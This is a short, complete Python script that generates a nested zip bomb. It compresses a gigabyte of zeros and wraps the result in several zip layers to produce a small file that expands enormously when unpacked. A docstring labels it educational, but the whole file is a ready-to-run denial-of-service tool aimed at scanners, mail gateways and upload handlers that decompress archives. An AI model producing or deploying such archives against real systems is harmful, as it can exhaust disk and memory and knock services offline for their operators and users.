import zipfile
import io

def create_zip_bomb(output_file="zip-bomb.zip", uncompressed_size_gb=1, layers=3):
    """
    Creates a nested zip bomb.
    
    WARNING: For educational purposes only.
    Do NOT deploy or distribute this file maliciously.
    
    Args:
        output_file: Name of the output zip file
        uncompressed_size_gb: Size of the innermost payload in GB
        layers: Number of nesting layers
    """

    print(f"[*] Creating {uncompressed_size_gb}GB payload...")

    # Create the innermost payload: highly compressible data (all zeros)

    payload_size = uncompressed_size_gb * 1024 * 1024 * 1024
    chunk = b'\x00' * (1024 * 1024)  # 1MB chunk of zeros

    # Compress the payload into an in-memory zip
    def make_zip_with_payload(payload_size, chunk):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED, compresslevel=9) as zf:
            # Write payload in chunks to avoid huge memory usage
            info = zipfile.ZipInfo("payload.bin")
            with zf.open(info, 'w') as f:
                written = 0
                while written < payload_size:
                    to_write = min(len(chunk), payload_size - written)
                    f.write(chunk[:to_write])
                    written += to_write
                    print(f"\r  Written: {written // (1024*1024)}MB / {payload_size // (1024*1024)}MB", end='')
        print()
        buf.seek(0)
        return buf.read()

    # Build innermost zip
    print(f"[*] Compressing payload (layer 1)...")
    current_zip = make_zip_with_payload(payload_size, chunk)
    print(f"    Compressed size: {len(current_zip) / 1024:.1f} KB")

    # Nest it in additional zip layers
    for layer in range(2, layers + 1):
        print(f"[*] Wrapping in layer {layer}...")
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED, compresslevel=9) as zf:
            zf.writestr(f"layer{layer-1}.zip", current_zip)
        current_zip = buf.getvalue()
        print(f"    Size after layer {layer}: {len(current_zip) / 1024:.1f} KB")

    # Write final file
    with open(output_file, 'wb') as f:
        f.write(current_zip)

    print(f"\n[+] Done! Created '{output_file}'")
    print(f"    Final compressed size : {len(current_zip) / 1024:.2f} KB")
    print(f"    Claimed uncompressed  : ~{uncompressed_size_gb}GB (per innermost layer)")

if __name__ == "__main__":
    create_zip_bomb(
        output_file="zip-bomb.zip",
        uncompressed_size_gb=1,
        layers=3
    )